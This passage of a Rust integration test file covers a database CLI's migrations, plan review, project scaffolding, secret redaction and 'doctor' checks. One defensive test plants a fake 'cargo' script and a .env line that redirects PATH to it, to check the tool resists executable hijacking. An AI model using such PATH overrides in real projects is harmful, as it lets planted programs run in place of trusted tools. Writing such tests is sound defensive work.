        zelyra_database::Backend::Sqlite => unreachable!(),
    };
    let status_column = expanded_schema
        .tables
        .iter()
        .find(|candidate| candidate.name == table)
        .unwrap()
        .columns
        .iter()
        .find(|column| column.name == "status")
        .unwrap();
    assert!(status_column.nullable);

    let delay_trigger = format!("zelyra_zdt_delay_{}_{}", std::process::id(), suffix);
    if postgres {
        zelyra_database::apply_postgres(
            &database_url,
            &format!(
                "CREATE FUNCTION {delay_trigger}() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN PERFORM pg_sleep(0.005); RETURN NEW; END $$; CREATE TRIGGER {delay_trigger} BEFORE UPDATE ON {quoted_table} FOR EACH ROW EXECUTE FUNCTION {delay_trigger}();"
            ),
        )
        .unwrap();
    } else {
        zelyra_database::apply_mariadb(
            &database_url,
            &format!(
                "CREATE TRIGGER `{delay_trigger}` BEFORE UPDATE ON {quoted_table} FOR EACH ROW SET @zelyra_test_delay = SLEEP(0.005);"
            ),
        )
        .unwrap();
    }
    let backfill = arguments("backfill", plan_id);
    let mut backfill_command = Command::new(binary());
    backfill_command
        .args(&backfill)
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut backfill_child = spawn_in_process_group(&mut backfill_command).unwrap();
    let mut interrupted_after_committed_batch = false;
    for _ in 0..300 {
        if backfill_child.try_wait().unwrap().is_some() {
            break;
        }
        let batch_query = format!(
            "SELECT completed_batches FROM _zelyra_zero_downtime_migrations WHERE plan_id='{}'",
            plan_id
        );
        let batch_output = if postgres {
            zelyra_database::query_postgres(&database_url, &batch_query).unwrap()
        } else {
            zelyra_database::query_mariadb(&database_url, &batch_query).unwrap()
        };
        let committed_batches = batch_output
            .lines()
            .find_map(|line| line.trim().parse::<u64>().ok())
            .unwrap_or_default();
        if committed_batches > 0 && backfill_child.try_wait().unwrap().is_none() {
            interrupted_after_committed_batch = kill_process_group(&backfill_child);
            if interrupted_after_committed_batch {
                let _ = backfill_child.wait();
            }
            break;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    if backfill_child.try_wait().unwrap().is_none() {
        interrupted_after_committed_batch = kill_process_group(&backfill_child);
        if interrupted_after_committed_batch {
            let _ = backfill_child.wait();
        }
    }
    #[cfg(unix)]
    if !interrupted_after_committed_batch {
        let output = backfill_child.wait_with_output().unwrap();
        panic!(
            "backfill finished before the test could terminate its process group (status: {:?}); stdout: {}; stderr: {}",
            output.status.code(),
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
    }
    let interrupted_batches = {
        let query = format!(
            "SELECT completed_batches FROM _zelyra_zero_downtime_migrations WHERE plan_id='{}'",
            plan_id
        );
        let output = if postgres {
            zelyra_database::query_postgres(&database_url, &query).unwrap()
        } else {
            zelyra_database::query_mariadb(&database_url, &query).unwrap()
        };
        output
            .lines()
            .find_map(|line| line.trim().parse::<u64>().ok())
            .unwrap_or_default()
    };
    assert!(interrupted_batches > 0);
    if postgres {
        zelyra_database::apply_postgres(
            &database_url,
            &format!(
                "DROP TRIGGER {delay_trigger} ON {quoted_table}; DROP FUNCTION {delay_trigger}();"
            ),
        )
        .unwrap();
    } else {
        zelyra_database::apply_mariadb(&database_url, &format!("DROP TRIGGER `{delay_trigger}`"))
            .unwrap();
    }
    let mut backfill_complete = false;
    for _ in 0..4 {
        let output = run(&backfill);
        assert!(
            output.status.success(),
            "stdout: {}\nstderr: {}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        let phase_query = format!(
            "SELECT phase_index FROM _zelyra_zero_downtime_migrations WHERE plan_id='{}'",
            plan_id
        );
        let phase_output = if postgres {
            zelyra_database::query_postgres(&database_url, &phase_query).unwrap()
        } else {
            zelyra_database::query_mariadb(&database_url, &phase_query).unwrap()
        };
        let phase_index = phase_output
            .lines()
            .find_map(|line| line.trim().parse::<usize>().ok())
            .unwrap_or_default();
        if phase_index >= 2 {
            backfill_complete = true;
            break;
        }
    }
    assert!(
        backfill_complete,
        "bounded backfill did not finish after resumption"
    );
    let resume_noop = run(&backfill);
    assert!(resume_noop.status.success());
    assert!(String::from_utf8_lossy(&resume_noop.stdout).contains("already complete"));
    let remaining =
        zelyra_database::count_null_values(&database_url, backend, &table, "status").unwrap();
    assert_eq!(remaining, 0);

    let contract = arguments("contract", plan_id);
    let missing_confirmation = run(&contract);
    assert_eq!(missing_confirmation.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&missing_confirmation.stderr).contains("--confirm-contract"));
    let mut confirmed_contract = contract;
    confirmed_contract.push("--confirm-contract".to_owned());
    let contracted = run(&confirmed_contract);
    assert!(
        contracted.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&contracted.stdout),
        String::from_utf8_lossy(&contracted.stderr)
    );
    let final_schema = match backend {
        zelyra_database::Backend::Postgres => {
            zelyra_database::inspect_postgres(&database_url).unwrap()
        }
        zelyra_database::Backend::MariaDb => {
            zelyra_database::inspect_mariadb(&database_url).unwrap()
        }
        zelyra_database::Backend::Sqlite => unreachable!(),
    };
    assert!(
        !final_schema
            .tables
            .iter()
            .find(|candidate| candidate.name == table)
            .unwrap()
            .columns
            .iter()
            .find(|column| column.name == "status")
            .unwrap()
            .nullable
    );

    let history_args = vec![
        "db".to_owned(),
        "history".to_owned(),
        source.to_string_lossy().into_owned(),
        "--format=json".to_owned(),
    ];
    let history = run(&history_args);
    assert!(history.status.success());
    let entries: serde_json::Value = serde_json::from_slice(&history.stdout).unwrap();
    assert!(entries.as_array().unwrap().iter().any(|entry| {
        entry["migration_kind"] == "zero_downtime"
            && entry["plan_id"] == plan_id
            && entry["status"] == "applied"
            && entry["phase_index"] == 3
            && entry["completed_batches"].as_u64().unwrap_or_default() > 0
    }));
    let drop = format!("DROP TABLE {quoted_table}");
    if postgres {
        zelyra_database::apply_postgres(&database_url, &drop).unwrap();
    } else {
        zelyra_database::apply_mariadb(&database_url, &drop).unwrap();
    }
}

#[test]
fn db_plan_reverse_id_applies_only_after_restoring_source_and_reviewing_it() {
    let directory = temporary_directory("reviewed-reverse-plan");
    fs::create_dir_all(&directory).unwrap();
    let database_path = directory.join("current.sqlite");
    let database_url = format!("sqlite://{}", database_path.display());
    zelyra_database::apply_sqlite(
        &database_url,
        "CREATE TABLE customers (id INTEGER PRIMARY KEY AUTOINCREMENT);",
    )
    .unwrap();
    let old_source = temporary_source(
        "reviewed-reverse-old",
        "database main { engine: sqlite database: \"zelyra_test\" }\ntable customers { id: Id primary auto }\n",
    );
    let new_source = temporary_source(
        "reviewed-reverse-new",
        "database main { engine: sqlite database: \"zelyra_test\" }\ntable customers { id: Id primary auto name: String(30) required }\n",
    );
    let run_plan = |source: &std::path::Path| {
        Command::new(binary())
            .args(["db", "plan"])
            .arg(source)
            .args(["--format=json"])
            .env("DATABASE_URL", &database_url)
            .env_remove("ZELYRA_DATABASE_MAIN_URL")
            .output()
            .unwrap()
    };
    let forward_plan = run_plan(&new_source);
    assert!(forward_plan.status.success());
    let forward_json: serde_json::Value = serde_json::from_slice(&forward_plan.stdout).unwrap();
    let forward_id = forward_json["plan_id"].as_str().unwrap();
    let reverse_id = forward_json["rollback"]["plan_id"].as_str().unwrap();

    let apply_forward = Command::new(binary())
        .args(["db", "apply"])
        .arg(&new_source)
        .args(["--allow-risky", "--plan-id", forward_id])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        apply_forward.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&apply_forward.stdout),
        String::from_utf8_lossy(&apply_forward.stderr)
    );
    assert!(zelyra_database::inspect_sqlite(&database_url)
        .unwrap()
        .tables[0]
        .columns
        .iter()
        .any(|column| column.name == "name"));

    let reviewed_reverse = run_plan(&old_source);
    assert!(reviewed_reverse.status.success());
    let reverse_json: serde_json::Value = serde_json::from_slice(&reviewed_reverse.stdout).unwrap();
    assert_eq!(reverse_json["plan_id"], reverse_id);
    let apply_reverse = Command::new(binary())
        .args(["db", "apply"])
        .arg(&old_source)
        .args(["--allow-risky", "--plan-id", reverse_id])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        apply_reverse.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&apply_reverse.stdout),
        String::from_utf8_lossy(&apply_reverse.stderr)
    );
    let restored = zelyra_database::inspect_sqlite(&database_url).unwrap();
    let customers = restored
        .tables
        .iter()
        .find(|table| table.name == "customers")
        .unwrap();
    assert!(!customers.columns.iter().any(|column| column.name == "name"));

    fs::remove_file(&old_source).unwrap();
    fs::remove_dir_all(old_source.parent().unwrap()).unwrap();
    fs::remove_file(&new_source).unwrap();
    fs::remove_dir_all(new_source.parent().unwrap()).unwrap();
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn db_apply_rejects_a_stale_reviewed_plan_before_applying_sql() {
    let directory = temporary_directory("stale-migration-plan");
    fs::create_dir_all(&directory).unwrap();
    let database_path = directory.join("current.sqlite");
    let database_url = format!("sqlite://{}", database_path.display());
    zelyra_database::apply_sqlite(
        &database_url,
        "CREATE TABLE customers (id INTEGER PRIMARY KEY AUTOINCREMENT);",
    )
    .unwrap();
    let source = temporary_source(
        "stale-migration-plan",
        "database main { engine: sqlite database: \"zelyra_test\" }\ntable customers { id: Id primary auto name: String(30) required }\n",
    );
    let plan = Command::new(binary())
        .args(["db", "plan", source.to_str().unwrap(), "--format=json"])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        plan.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&plan.stdout),
        String::from_utf8_lossy(&plan.stderr)
    );
    let plan_json: serde_json::Value = serde_json::from_slice(&plan.stdout).unwrap();
    let old_plan_id = plan_json["plan_id"].as_str().unwrap();

    // An unrelated table changes the reviewed schema fingerprint without
    // changing the pending customers-column migration.
    zelyra_database::apply_sqlite(
        &database_url,
        "CREATE TABLE unrelated (id INTEGER PRIMARY KEY);",
    )
    .unwrap();
    let stale_apply = Command::new(binary())
        .args(["db", "apply"])
        .arg(&source)
        .args(["--allow-risky", "--plan-id", old_plan_id])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert_eq!(stale_apply.status.code(), Some(1));
    let stale_stderr = String::from_utf8_lossy(&stale_apply.stderr);
    assert!(stale_stderr.contains("E-DB-007"), "{stale_stderr}");
    assert!(
        stale_stderr.contains("no SQL was applied"),
        "{stale_stderr}"
    );
    let empty_history = Command::new(binary())
        .args(["db", "history", source.to_str().unwrap(), "--format=json"])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(empty_history.status.success());
    assert_eq!(
        serde_json::from_slice::<serde_json::Value>(&empty_history.stdout).unwrap(),
        serde_json::json!([])
    );
    assert_eq!(
        zelyra_database::query_sqlite(
            &database_url,
            "SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name='_zelyra_schema_history'"
        )
        .unwrap()
        .trim(),
        "0"
    );
    let after_stale_apply = zelyra_database::inspect_sqlite(&database_url).unwrap();
    let customers = after_stale_apply
        .tables
        .iter()
        .find(|table| table.name == "customers")
        .unwrap();
    assert!(!customers.columns.iter().any(|column| column.name == "name"));
    assert!(after_stale_apply
        .tables
        .iter()
        .any(|table| table.name == "unrelated"));

    let fresh_plan = Command::new(binary())
        .args(["db", "plan", source.to_str().unwrap(), "--format=json"])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(fresh_plan.status.success());
    let fresh_plan_json: serde_json::Value = serde_json::from_slice(&fresh_plan.stdout).unwrap();
    let fresh_plan_id = fresh_plan_json["plan_id"].as_str().unwrap();
    assert_ne!(old_plan_id, fresh_plan_id);
    let apply = Command::new(binary())
        .args(["db", "apply"])
        .arg(&source)
        .args(["--allow-risky", "--plan-id", fresh_plan_id])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        apply.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&apply.stdout),
        String::from_utf8_lossy(&apply.stderr)
    );
    let after_apply = zelyra_database::inspect_sqlite(&database_url).unwrap();
    let customers = after_apply
        .tables
        .iter()
        .find(|table| table.name == "customers")
        .unwrap();
    assert!(customers.columns.iter().any(|column| column.name == "name"));
    assert!(!after_apply
        .tables
        .iter()
        .any(|table| table.name == "_zelyra_schema_history"));

    let history = Command::new(binary())
        .args(["db", "history", source.to_str().unwrap(), "--format=json"])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(
        history.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&history.stdout),
        String::from_utf8_lossy(&history.stderr)
    );
    let history_json: serde_json::Value = serde_json::from_slice(&history.stdout).unwrap();
    assert_eq!(history_json.as_array().unwrap().len(), 1);
    assert_eq!(history_json[0]["status"], "applied");
    assert_eq!(history_json[0]["plan_id"], fresh_plan_id);
    assert_eq!(
        history_json[0]["completed_changes"],
        history_json[0]["change_count"]
    );
    zelyra_database::query_sqlite(
        &database_url,
        "UPDATE _zelyra_schema_history SET status='running'",
    )
    .unwrap();
    let interrupted = Command::new(binary())
        .args(["db", "history", source.to_str().unwrap(), "--format=json"])
        .env("DATABASE_URL", &database_url)
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .unwrap();
    assert!(interrupted.status.success());
    let interrupted_json: serde_json::Value = serde_json::from_slice(&interrupted.stdout).unwrap();
    assert_eq!(interrupted_json[0]["status"], "interrupted");
    assert_eq!(
        zelyra_database::query_sqlite(&database_url, "SELECT status FROM _zelyra_schema_history",)
            .unwrap()
            .trim(),
        "interrupted"
    );

    fs::remove_file(&source).unwrap();
    fs::remove_dir_all(source.parent().unwrap()).unwrap();
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn init_creates_a_ready_commented_mariadb_env() {
    let directory = temporary_directory("init-env-defaults");
    let database_host_port = free_test_port();
    let web_host_port = free_test_port();
    let output = run(&[
        "init",
        directory.to_str().unwrap(),
        "--mariadb",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let env_file = fs::read_to_string(directory.join(".env")).unwrap();
    assert!(env_file.contains("MARIADB_DATABASE=zelyra_app"));
    assert!(env_file.contains("MARIADB_USER=zelyra"));
    assert!(env_file.contains("MARIADB_PASSWORD="));
    assert!(env_file.contains("MARIADB_ROOT_PASSWORD="));
    assert!(env_file.contains("ZELYRA_LANGUAGE=de"));
    assert!(env_file.contains("ZELYRA_LEVEL=learn"));
    assert!(env_file.contains("# ZELYRA_FEATURE_API=true"));
    assert!(env_file.contains(&format!("ZELYRA_DB_HOST_PORT={database_host_port}")));
    assert!(
        env_file
            .find(&format!("ZELYRA_DB_HOST_PORT={database_host_port}"))
            .unwrap()
            < env_file
                .find("ZELYRA_DATABASE_MAIN_URL=mariadb://")
                .unwrap()
    );
    assert!(!env_file
        .lines()
        .any(|line| line == "ZELYRA_FEATURE_API=true"));
    assert!(!env_file.contains("change-me"));
    assert!(directory.join(".env.example").is_file());
    assert!(directory.join("locales/de.json").is_file());
    assert!(directory.join("locales/en.json").is_file());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn init_with_mariadb_preserves_an_existing_main_without_adding_an_unused_database_module() {
    let directory = temporary_directory("init-existing-main-mariadb");
    fs::create_dir_all(&directory).unwrap();
    let main_source = "fn main() {\n    print(\"existing application\")\n}\n";
    fs::write(directory.join("main.zyl"), main_source).unwrap();

    let web_host_port = free_test_port();
    let database_host_port = free_test_port();
    let output = run(&[
        "init",
        directory.to_str().unwrap(),
        "--mariadb",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);

    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        fs::read_to_string(directory.join("main.zyl")).unwrap(),
        main_source
    );
    assert!(!directory.join("src/database.zyl").exists());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn default_mariadb_web_starter_is_catalog_localized_and_checkable() {
    let directory = temporary_directory("new-mariadb-starter-localized");
    let database_host_port = free_test_port();
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--mariadb",
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_generated_database_module(&directory);
    let source = fs::read_to_string(directory.join("main.zyl")).unwrap();
    assert!(source.contains("<html data-z-ui data-zelyra-language>"));
    assert!(source.contains("<AppShell id=\"starter\""));
    assert!(source.contains("<Card title=\"@i18n:starter.home_title\">"));
    assert!(source.contains("data-zelyra-language"));
    assert!(source.contains("title=\"@i18n:starter.workspace_title\""));
    assert!(!source.contains("A clear start for your next application."));

    let checked = run(&["check", directory.join("main.zyl").to_str().unwrap()]);
    assert!(
        checked.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&checked.stdout),
        String::from_utf8_lossy(&checked.stderr)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_mariadb_crud_template_is_self_contained() {
    let directory = temporary_directory("new-mariadb-crud-template");
    let database_host_port = free_test_port();
    let web_host_port = free_test_port();
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--template",
        "mariadb-crud",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_generated_database_module(&directory);
    let source = fs::read_to_string(directory.join("main.zyl")).unwrap();
    let config = fs::read_to_string(directory.join("zelyra.toml")).unwrap();
    assert!(source.contains("table departments"));
    assert!(source.contains("form MachineCreate -> machines"));
    assert!(source.contains("crud Machine -> machines"));
    assert!(source.contains("import \"zelyra/ui\" as ui"));
    assert!(source.contains("<AppShell id=\"machines\""));
    assert!(config.contains("engine = \"mariadb\""));
    assert!(directory.join("docker-compose.mariadb.yml").is_file());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_mariadb_auth_template_is_self_contained() {
    let directory = temporary_directory("new-mariadb-auth-template");
    let database_host_port = free_test_port();
    let web_host_port = free_test_port();
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--template",
        "mariadb-auth",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_generated_database_module(&directory);
    let source = fs::read_to_string(directory.join("main.zyl")).unwrap();
    let config = fs::read_to_string(directory.join("zelyra.toml")).unwrap();
    assert!(source.contains("auth users"));
    assert!(source.contains("table auth_sessions"));
    assert!(source.contains("requires auth"));
    assert!(source.contains("permits \"admin.view\""));
    assert!(source.contains("import \"zelyra/ui\" as ui"));
    assert!(source.contains("<AppShell id=\"admin\""));
    assert!(config.contains("engine = \"mariadb\""));
    assert!(directory.join(".env.example").is_file());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_mariadb_business_template_is_self_contained() {
    let directory = temporary_directory("new-mariadb-business-template");
    let database_host_port = free_test_port();
    let web_host_port = free_test_port();
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--template",
        "mariadb-business",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        output.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert_generated_database_module(&directory);
    let source = fs::read_to_string(directory.join("main.zyl")).unwrap();
    let config = fs::read_to_string(directory.join("zelyra.toml")).unwrap();
    assert!(source.contains("auth users"));
    assert!(source.contains("auth_audit_log"));
    assert!(source.contains("crud Customer -> customers"));
    assert!(source.contains("api GET \"/api/customers/{id}\""));
    assert!(source.contains("form CustomerQuickCreate -> customers"));
    assert!(config.contains("engine = \"mariadb\""));
    assert!(directory.join("docker-compose.mariadb.yml").is_file());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn new_rejects_an_invalid_web_port_before_creating_a_project() {
    let directory = temporary_directory("invalid-web-port");
    let output = run(&[
        "new",
        directory.to_str().unwrap(),
        "--mariadb",
        "--web-port",
        "65536",
    ]);
    assert_eq!(output.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&output.stderr).contains("E-CLI-001"));
    assert!(!directory.exists());
}

#[test]
fn web_port_requires_the_mariadb_web_template() {
    let directory = temporary_directory("web-port-without-mariadb");
    let output = run(&["new", directory.to_str().unwrap(), "--web-port", "8080"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&output.stderr).contains("--mariadb"));
    assert!(!directory.exists());
}

#[test]
fn host_port_requires_the_mariadb_web_template() {
    let directory = temporary_directory("host-port-without-mariadb");
    let output = run(&["new", directory.to_str().unwrap(), "--host-port", "18080"]);
    assert_eq!(output.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&output.stderr).contains("--mariadb"));
    assert!(!directory.exists());
}

#[test]
fn setup_creates_a_local_env_without_printing_or_overwriting_secrets() {
    let directory = temporary_directory("setup-env");
    let database_host_port = free_test_port();
    let web_host_port = free_test_port();
    let scaffold = run(&[
        "new",
        directory.to_str().unwrap(),
        "--mariadb",
        "--web-port",
        "8080",
        "--host-port",
        &web_host_port,
        "--db-host-port",
        &database_host_port,
    ]);
    assert!(
        scaffold.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&scaffold.stdout),
        String::from_utf8_lossy(&scaffold.stderr)
    );
    fs::remove_file(directory.join(".env")).unwrap();

    let setup = run(&["setup", directory.to_str().unwrap()]);
    assert!(
        setup.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&setup.stdout),
        String::from_utf8_lossy(&setup.stderr)
    );
    let stdout = String::from_utf8_lossy(&setup.stdout);
    assert!(!stdout.contains("MARIADB_PASSWORD"));
    assert!(!stdout.contains("change-me"));
    let env_file = directory.join(".env");
    let env_example = fs::read_to_string(directory.join(".env.example")).unwrap();
    let contents = fs::read_to_string(&env_file).unwrap();
    assert!(contents.contains("# ZELYRA_WEB_PORT=8080"));
    assert!(contents.contains(&format!("# ZELYRA_HOST_PORT={web_host_port}")));
    assert!(contents.contains(
        env_example
            .lines()
            .find(|line| line.starts_with("ZELYRA_DB_HOST_PORT="))
            .unwrap()
    ));
    assert!(!contents.contains("change-me"));
    assert!(contents.contains("ZELYRA_DATABASE_MAIN_URL=mariadb://zelyra:"));
    assert!(contents.contains("ZELYRA_DB_CONNECT_TIMEOUT_SECS=10"));
    assert!(contents.contains("ZELYRA_DB_QUERY_TIMEOUT_SECS=30"));
    assert!(contents.contains("ZELYRA_DB_POOL_MAX_SIZE=8"));
    assert!(contents.contains("ZELYRA_DB_POOL_WAIT_TIMEOUT_SECS=10"));
    assert!(contents.contains("MARIADB_PASSWORD="));
    assert!(contents.contains("MARIADB_ROOT_PASSWORD="));

    let doctor = run(&[
        "doctor",
        directory.join("main.zyl").to_str().unwrap(),
        "--env-file",
        env_file.to_str().unwrap(),
        "--port",
        "18080",
        "--json",
    ]);
    let doctor_document: serde_json::Value = serde_json::from_slice(&doctor.stdout).unwrap();
    let doctor_checks = doctor_document["checks"].as_array().unwrap();
    assert!(doctor_checks
        .iter()
        .any(|check| check["name"] == "env_file"));
    assert!(doctor_checks
        .iter()
        .any(|check| check["name"] == "docker_compose"));
    assert!(!String::from_utf8_lossy(&doctor.stdout).contains("change-me"));
    let database_password = contents
        .lines()
        .find_map(|line| line.strip_prefix("MARIADB_PASSWORD="))
        .unwrap();
    assert!(!String::from_utf8_lossy(&doctor.stdout).contains(database_password));

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            fs::metadata(&env_file).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }

    let original = contents;
    let second_setup = run(&["setup", directory.to_str().unwrap()]);
    assert!(second_setup.status.success());
    assert!(String::from_utf8_lossy(&second_setup.stdout).contains("kept existing"));
    assert_eq!(fs::read_to_string(env_file).unwrap(), original);
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn doctor_explicit_environment_file_is_not_shadowed_by_project_dotenv() {
    let directory = temporary_directory("doctor-explicit-env-file");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    let project_env = directory.join(".env");
    let explicit_env = directory.join(".env.e2e");
    fs::write(&source, "database main { engine: mariadb }\nfn main() {}\n").unwrap();
    fs::write(
        &project_env,
        "ZELYRA_DATABASE_MAIN_URL=not-a-valid-database-url\n",
    )
    .unwrap();
    fs::write(
        &explicit_env,
        "ZELYRA_DATABASE_MAIN_URL=mariadb://doctor:secret@127.0.0.1:1/doctor_db\n",
    )
    .unwrap();

    let output = Command::new(binary())
        .args([
            "doctor",
            source.to_str().unwrap(),
            "--env-file",
            explicit_env.to_str().unwrap(),
            "--port",
            &free_test_port(),
            "--json",
        ])
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("doctor should honor its explicitly selected environment file");
    assert!(!output.status.success());
    let document: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let database_check = document["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|check| check["name"] == "database")
        .expect("doctor should report a database check");
    assert_eq!(database_check["category"], "connectivity");
    assert_eq!(database_check["status"], "fail");
    assert!(!String::from_utf8_lossy(&output.stdout).contains("secret"));

    let process_override = Command::new(binary())
        .args([
            "doctor",
            source.to_str().unwrap(),
            "--env-file",
            explicit_env.to_str().unwrap(),
            "--port",
            &free_test_port(),
            "--json",
        ])
        .env("ZELYRA_DATABASE_MAIN_URL", "not-a-valid-database-url")
        .env_remove("DATABASE_URL")
        .output()
        .expect("doctor should retain explicit process-environment precedence");
    assert!(!process_override.status.success());
    let document: serde_json::Value = serde_json::from_slice(&process_override.stdout).unwrap();
    let database_check = document["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|check| check["name"] == "database")
        .expect("doctor should report the process-environment database check");
    assert_eq!(database_check["category"], "configuration");
    assert_eq!(database_check["status"], "fail");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn database_setup_expands_generated_local_port_placeholder_from_project_dotenv() {
    let directory = temporary_directory("database-setup-dotenv-port");
    fs::create_dir_all(&directory).unwrap();
    let source = directory.join("main.zyl");
    fs::write(&source, "database main { engine: mariadb }\nfn main() {}\n").unwrap();
    fs::write(
        directory.join(".env"),
        "ZELYRA_DB_HOST_PORT=1\nZELYRA_DATABASE_MAIN_URL=mariadb://zelyra:secret@127.0.0.1:${ZELYRA_DB_HOST_PORT:-3306}/zelyra_app\n",
    )
    .unwrap();

    let output = Command::new(binary())
        .args(["db", "setup", source.to_str().unwrap()])
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .env_remove("ZELYRA_DB_HOST_PORT")
        .output()
        .expect("db setup should parse the generated project URL");
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr).to_ascii_lowercase();
    assert!(stderr.contains("error[e-db-005]"), "{stderr}");
    assert!(stderr.contains("connection refused"), "{stderr}");
    assert!(!stderr.contains("invalid tcp port"), "{stderr}");
    assert!(!stderr.contains("secret"), "{stderr}");
    fs::remove_dir_all(directory).unwrap();
}

#[cfg(unix)]
#[test]
fn project_dotenv_cannot_replace_the_path_used_by_doctor_subprocesses() {
    use std::os::unix::fs::PermissionsExt;

    let (directory, _) = temporary_project_source("dotenv-subprocess-path", "fn main() {}");
    let directory = directory.canonicalize().unwrap();
    let tools = directory.join("tools");
    fs::create_dir(&tools).unwrap();
    let cargo = tools.join("cargo");
    fs::write(&cargo, "#!/bin/sh\n: > ran-project-cargo\n").unwrap();
    fs::set_permissions(&cargo, fs::Permissions::from_mode(0o700)).unwrap();
    fs::write(
        directory.join(".env"),
        format!("PATH=\"{}\"\n", tools.display()),
    )
    .unwrap();

    let output = Command::new(binary())
        .args(["doctor", "main.zyl", "--json"])
        .current_dir(&directory)
        .env_remove("PATH")
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("doctor should use the host's executable search path");
    assert!(serde_json::from_slice::<serde_json::Value>(&output.stdout).is_ok());
    assert!(!directory.join("ran-project-cargo").exists());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn doctor_reports_unreachable_database_without_exposing_credentials() {
    let directory = temporary_directory("doctor-unreachable-database");
    fs::create_dir_all(&directory).unwrap();
    let secret = "doctor-secret-redaction";
    let env_file = directory.join(".env");
    fs::write(
        &env_file,
        format!("DATABASE_URL=mariadb://doctor:{secret}@127.0.0.1:1/doctor_db\n"),
    )
    .unwrap();

    let output = run(&[
